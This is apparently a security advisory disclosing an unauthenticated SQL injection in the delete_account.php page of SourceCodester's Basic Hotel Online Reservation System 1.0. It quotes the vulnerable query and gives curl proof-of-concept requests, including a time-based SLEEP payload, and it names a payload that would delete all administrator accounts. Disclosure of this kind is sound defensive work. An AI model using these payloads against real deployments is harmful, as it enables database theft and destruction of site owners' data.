# SourceCodester Basic Hotel Online Reservation System 1.0 — Unauthenticated SQL Injection in admin/delete_account.php

## Product
- **Product:** Basic Hotel Online Reservation System (HOR)
- **Vendor:** SourceCodester (author: janobe)
- **Version:** 1.0
- **Download:** https://www.sourcecodester.com/ (Basic Hotel Online Reservation System using PHP)

## Vulnerability
- **Type:** SQL Injection (CWE-89); also Missing Authorization (CWE-862)
- **Authentication required:** No — the file contains no session/authorization check (it only `require_once 'connect.php'`, runs the query, and redirects)
- **Affected file:** `admin/delete_account.php` (line 3)
- **Affected parameter:** `admin_id`
- **Endpoint:** `GET/POST /HOR/admin/delete_account.php?admin_id=<payload>`

The `admin_id` value is taken directly from `$_REQUEST` and concatenated into a DELETE statement without escaping or parameterization:

```php
$conn->query("DELETE FROM `admin` WHERE `admin_id` = '$_REQUEST[admin_id]'") or die(mysqli_error());
```

## Proof of Concept
Tested on a local deployment (PHP 7.4 + MariaDB 10.6) at `http://127.0.0.1:8081/HOR/`.

**Control** — clean numeric id, ~0.01s, no error:
```bash
curl -s -o /dev/null -w "%{time_total}\n" "http://127.0.0.1:8081/HOR/admin/delete_account.php?admin_id=99999"
```

**Injection break** — a single quote raises a MySQL error at `delete_account.php:3`:
```bash
curl -s "http://127.0.0.1:8081/HOR/admin/delete_account.php?admin_id=99999%27"
```

**Time-based blind (non-destructive)** — `SLEEP` only fires when the WHERE matches nothing, so no row is deleted:
```bash
curl -s -o /dev/null -w "%{time_total}\n" --get \
  "http://127.0.0.1:8081/HOR/admin/delete_account.php" \
  --data-urlencode "admin_id=0' OR SLEEP(3)-- -"
```
Result: response delayed ~3.03s (vs ~0.01s control), confirming exploitable time-based blind SQL injection. `SELECT count(*) FROM admin` was unchanged after the test (PoC was non-destructive).

## Impact
An unauthenticated remote attacker can (1) extract the full database via time-based blind SQL injection, and (2) because there is no authorization check, delete arbitrary rows — including all administrator accounts (e.g. `admin_id=0' OR '1'='1`) — denying access to the application. No credentials required.

## CVSS 3.1
9.8 (Critical) — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

## Discoverer
Shamsiddin Yuldashev
